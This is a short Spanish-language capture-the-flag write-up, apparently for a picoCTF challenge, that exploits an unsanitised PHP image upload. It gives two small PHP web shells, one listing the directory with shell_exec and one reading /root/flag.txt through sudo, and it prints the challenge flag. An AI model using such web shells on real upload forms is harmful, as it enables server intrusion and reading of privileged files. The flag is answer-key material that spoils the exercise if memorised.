En esta nos dan una pagina donde nos permite subir imagenes. Probamos subir cualquier cosa y vemos que por detras se esta corriendo un codigo en php y no esta sanitizado, es decir podemos subir cualquier cosa no solo imagenes.

En este caso podemos probar subir un archivo php (sin modificar los magic numbers)
probe con 
```
<?php

$salida = shell_exec('ls');

echo "<pre>$salida</pre>";

?>
```

y vemos que imprime el contenido del directorio

ahora nos dicen que la flag se encuentra en el directorio root
el problema es que si corremos el comando whoami vemos que somos el usuario www-data por ende no tenemos acceso al directorio root. 

Podemos intentar buscar algun script vulnerable que este corriendo root o simplemente podemos probar si el comando sudo funciona
probamos 
```
<?php

$salida = shell_exec('sudo cat /root/flag.txt');

echo "<pre>$salida</pre>";

?>
```
y obtenemos la flag

```
picoCTF{wh47_c4n_u_d0_wPHP_d698d800}
```
